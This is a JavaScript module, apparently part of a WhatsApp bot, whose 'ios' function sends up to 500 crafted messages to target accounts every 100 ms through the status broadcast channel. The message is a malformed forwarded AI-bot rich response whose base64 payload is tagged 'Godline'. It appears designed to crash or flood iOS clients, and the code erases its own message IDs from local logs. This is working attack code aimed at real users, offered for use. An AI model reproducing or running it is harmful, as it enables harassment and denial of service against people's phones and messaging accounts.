const memoryGuard = require('../utils/memoryGuard');
const {
  sleep,
  markFloodMsgId,
  isSocketOpen,
  waitForSocketBackpressure,
  reclaimServerMemoryIfNeeded
} = require('../utils/floodGuard');

let chalk;
try {
  chalk = require('chalk');
} catch (_) {
  const pass = (s) => String(s);
  chalk = { blue: pass, green: pass, red: pass, yellow: pass };
}

async function ios(sock, target, countOverride) {
  const parsedCount = parseInt(String(countOverride || ''), 10);
  const quantia = (Number.isFinite(parsedCount) && parsedCount > 0)
    ? Math.min(parsedCount, 500)
    : 500;
  const tempo = 100;

  const jidList = (Array.isArray(target) ? target : [target]).filter(Boolean);
  let success = 0;
  let fail = 0;
  let consecutiveFails = 0;

  console.log(
    chalk.blue(
      `🚀 [IOS] Sending ${quantia} messages to ${jidList.join(", ")} (interval ${tempo}ms)`
    )
  );

  const payload = {
    botForwardedMessage: {
      message: {
        richResponseMessage: {
          messageType: 1,
          unifiedResponse: {
            data: Buffer.from(
              JSON.stringify({
                __typename: "GenAIUnifiedResponse",
                response_id: "Godline",
                sections: [
                  {
                    __typename: "GenAIUnifiedResponseSection",
                    view_model: Array.from({ length: 5 }, () => ({})),
                  },
                ],
              })
            ).toString("base64"),
          },
          contextInfo: {
            forwardingScore: 1,
            isForwarded: true,
            forwardOrigin: 4,
            forwardedAiBotMessageInfo: { botJid: "0@bot" },
          },
        },
      },
    },
  };

  const options = {
    statusJidList: jidList,
    additionalNodes: [
      {
        tag: "meta",
        attrs: {},
        content: [
          {
            tag: "mentioned_users",
            attrs: {},
            content: jidList.map((x) => ({
              tag: "to",
              attrs: { jid: x },
            })),
          },
        ],
      },
    ],
  };

  for (let i = 0; i < quantia; i++) {
    if (!isSocketOpen(sock)) {
      fail++;
      break;
    }
    try {
      await waitForSocketBackpressure(sock, 256 * 1024);

      const msgId = await Promise.race([
        sock.relayMessage("status@broadcast", payload, options),
        new Promise((_, rej) => setTimeout(() => rej(new Error('Relay timeout (10s)')), 10000))
      ]);
      if (typeof msgId === 'string' && msgId) {
        markFloodMsgId(msgId);
        if (globalThis.messageLogs && typeof globalThis.messageLogs === 'object') {
          delete globalThis.messageLogs[msgId];
        }
      }
      success++;
      consecutiveFails = 0;
      console.log(
        chalk.green(
          `✅ [IOS ${i + 1}/${quantia}] success (✅ ${success} | ❌ ${fail})`
        )
      );
    } catch (err) {
      fail++;
      consecutiveFails++;
      const errMsg = String(err?.message || err || 'Relay failed');
      console.log(
        chalk.red(
          `❌ [IOS ${i + 1}/${quantia}] failed: ${errMsg} (✅ ${success} | ❌ ${fail})`
        )
      );
      if (/connection closed|not open|logged out|stream errored/i.test(errMsg) || consecutiveFails >= 5) {
        break;
      }
    }
    if ((i + 1) % 15 === 0) {
      await reclaimServerMemoryIfNeeded(memoryGuard, [], 220, 300);
    }
    if (i + 1 < quantia) await sleep(tempo);
  }

  console.log(
    chalk.yellow(
      `📊 [IOS] Complete! ✅ ${success} | ❌ ${fail} → ${jidList.join(", ")}`
    )
  );
  return { success, fail, total: quantia };
}

module.exports = { ios };
